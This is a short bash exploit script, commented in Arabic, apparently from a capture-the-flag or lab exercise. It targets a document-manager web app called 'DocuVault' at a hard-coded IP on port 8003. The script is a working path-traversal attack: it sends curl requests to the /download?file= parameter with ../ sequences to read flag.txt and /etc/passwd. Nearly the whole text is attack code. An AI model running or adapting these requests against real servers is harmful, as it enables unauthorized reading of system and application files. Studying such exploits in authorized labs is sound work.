#!/usr/bin/env bash
# DocuVault — Document Manager (Web, port 8003) — Path Traversal في ?file=
# نقطة الحقن: /download?file=<name>. لا تنقية للمسار، فـ ../ تخرج من مجلد الوثائق.
set -euo pipefail
BASE="http://18.185.109.103:8003"

echo "== 1) الطلب الطبيعي (وثيقة مشروعة) =="
curl -s "$BASE/download?file=hr_policy_leave.txt" | head -c 120; echo; echo

echo "== 2) اجتياز المسار لقراءة flag.txt في جذر الخدمة =="
# مستوى واحد ../ يبقى داخل مجلد الوثائق؛ مستويان يصلان لجذر التطبيق حيث flag.txt
curl -s -G --data-urlencode "file=../../flag.txt" "$BASE/download"; echo

echo "== إثبات إضافي: قراءة /etc/passwd =="
curl -s -G --data-urlencode "file=../../../../etc/passwd" "$BASE/download" | head -3
